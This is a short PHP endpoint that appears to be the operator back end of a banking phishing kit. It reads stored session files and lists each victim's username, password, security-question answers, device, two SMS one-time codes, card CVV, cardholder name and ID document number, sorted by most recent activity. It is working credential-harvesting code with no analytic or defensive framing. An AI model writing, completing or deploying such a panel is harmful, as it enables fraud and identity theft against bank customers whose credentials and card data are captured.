<?php
require_once __DIR__ . '/_lib.php';
lib_exigir_clave();

$out = array();
foreach (glob(lib_dir() . '/*.json') ?: array() as $f) {
    $d = json_decode(@file_get_contents($f), true);
    if (!is_array($d)) continue;
    $p = $d['preguntas'] ?? array();
    $out[] = array(
        'sid'       => $d['sid'] ?? basename($f, '.json'),
        'usuario'   => $d['usuario'] ?? '',
        'clave'     => $d['clave'] ?? '',
        'page'      => $d['page'] ?? '',
        'estado'    => $d['estado'] ?? '',
        'visto'     => $d['visto'] ?? 0,
        'preguntas' => array('resp1' => $p['resp1'] ?? '', 'resp2' => $p['resp2'] ?? '', 'dispositivo' => $p['dispositivo'] ?? ''),
        'sms'       => $d['sms'] ?? '',
        'sms2'      => $d['sms2'] ?? '',
        'cvv'       => $d['cvv'] ?? '',
        'titular'   => $d['titular'] ?? '',
        'doc'       => $d['doc'] ?? ''
    );
}
usort($out, function ($a, $b) { return $b['visto'] <=> $a['visto']; });
lib_json(200, array('ok' => 1, 'sesiones' => $out));